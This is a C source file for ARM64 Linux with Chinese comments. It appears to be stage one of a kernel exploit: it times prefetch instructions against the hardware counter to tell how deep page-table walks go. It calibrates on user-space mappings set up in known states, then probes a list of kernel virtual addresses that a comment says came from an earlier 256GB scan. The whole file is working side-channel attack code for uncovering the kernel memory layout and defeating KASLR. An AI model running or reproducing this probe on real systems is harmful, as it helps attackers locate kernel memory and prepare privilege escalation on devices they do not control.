// stage1_levels.c — 页表层级标定：用用户态可控的 2 级/3 级走表地址，对照内核地址的计时档位
// 交错测量（每轮把所有探针各测一遍），取每探针多轮最小值，抵消 CPU 频漂
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sched.h>
#include <sys/mman.h>

static inline uint64_t ctr(void){ uint64_t v; __asm__ volatile("mrs %0, cntvct_el0":"=r"(v)); return v; }
static inline void prfm(uint64_t a){ __asm__ volatile("prfm pldl1keep, [%0]"::"r"(a)); }
static int REPS=256;
static int batch(uint64_t a){ uint64_t t0=ctr(); for(int i=0;i<REPS;i++) prfm(a); return (int)(ctr()-t0); }

#define NP 16
static uint64_t probe_addr[NP];
static const char *probe_name[NP];
static int np = 0;
static void add(const char *n, uint64_t a){ probe_name[np]=n; probe_addr[np]=a; np++; }

int main(int argc, char **argv){
    int rounds = 40;
    if (argc>1) rounds = atoi(argv[1]);

    /* ---- 用户态标定区 ---- */
    /* 2MB 对齐的映射区，先触碰 1 页 -> 分配 PTE 表 */
    uint64_t base = 0x7000000000ULL;              /* user 范围内未使用区 */
    void *r = mmap((void*)base, 0x400000, PROT_READ|PROT_WRITE,
                   MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED, -1, 0);
    if (r == MAP_FAILED) { perror("mmap"); return 1; }
    *(volatile char*)(base + 0x1000) = 1;          /* 触碰一页 -> 建 PTE 表 */

    add("U_permdeny(3lvl)", base + 0x1000);        /* 页表项存在但无权限 */
    mprotect((void*)(base + 0x1000), 0x1000, PROT_NONE);

    add("U_l3miss(3lvl)", base + 0x2000);          /* 同 2MB 内另一页：PTE 表在，条目空 */
    add("U_l2miss(2lvl)", 0x4000000000ULL);        /* 未触碰大区：PMD 空 */
    add("U_far_unmap",    0x6400000000ULL);        /* 更远未映射 */
    void *m2 = mmap((void*)0x5000000000ULL, 0x2000, PROT_READ|PROT_WRITE,
                    MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED, -1, 0);
    if (m2 != MAP_FAILED) { *((volatile char*)m2) = 1; add("U_present_4k", (uint64_t)m2); }

    /* ---- 内核参考点（之前 256GB 扫描里的三类代表） ---- */
    add("K_8000000000(C)", 0xffffff8000000000ULL);
    add("K_8008080000(C)", 0xffffff8008080000ULL);
    add("K_8740000000(D)", 0xffffff8740000000ULL);
    add("K_c000000000(D)", 0xffffffc000000000ULL);
    add("K_bfc0000000(C)", 0xffffffbfc0000000ULL);
    add("K_b91ae00000(B)", 0xffffffb91ae00000ULL);
    add("K_8736080000(?)", 0xffffff8736080000ULL);
    add("K_8735e80000(?)", 0xffffff8735e80000ULL);
    add("K_f340000000(C)", 0xfffffff340000000ULL);
    add("K_ffff000000(D)", 0xffffffc000000000ULL+0x1000);

    int best[NP], sum[NP];
    for (int i=0;i<np;i++){ best[i]=1<<30; sum[i]=0; }
    for (int rr=0; rr<rounds; rr++){
        for (int i=0;i<np;i++){
            int t1=batch(probe_addr[i]), t2=batch(probe_addr[i]);
            int t=t1<t2?t1:t2;
            if (t<best[i]) best[i]=t;
            sum[i]+=t;
        }
    }
    printf("%-20s %-18s %6s %8s\n","name","addr","min","avg");
    for (int i=0;i<np;i++){
        printf("%-20s %016llx %6d %8.1f\n", probe_name[i], (unsigned long long)probe_addr[i],
               best[i], (double)sum[i]/rounds);
    }
    return 0;
}
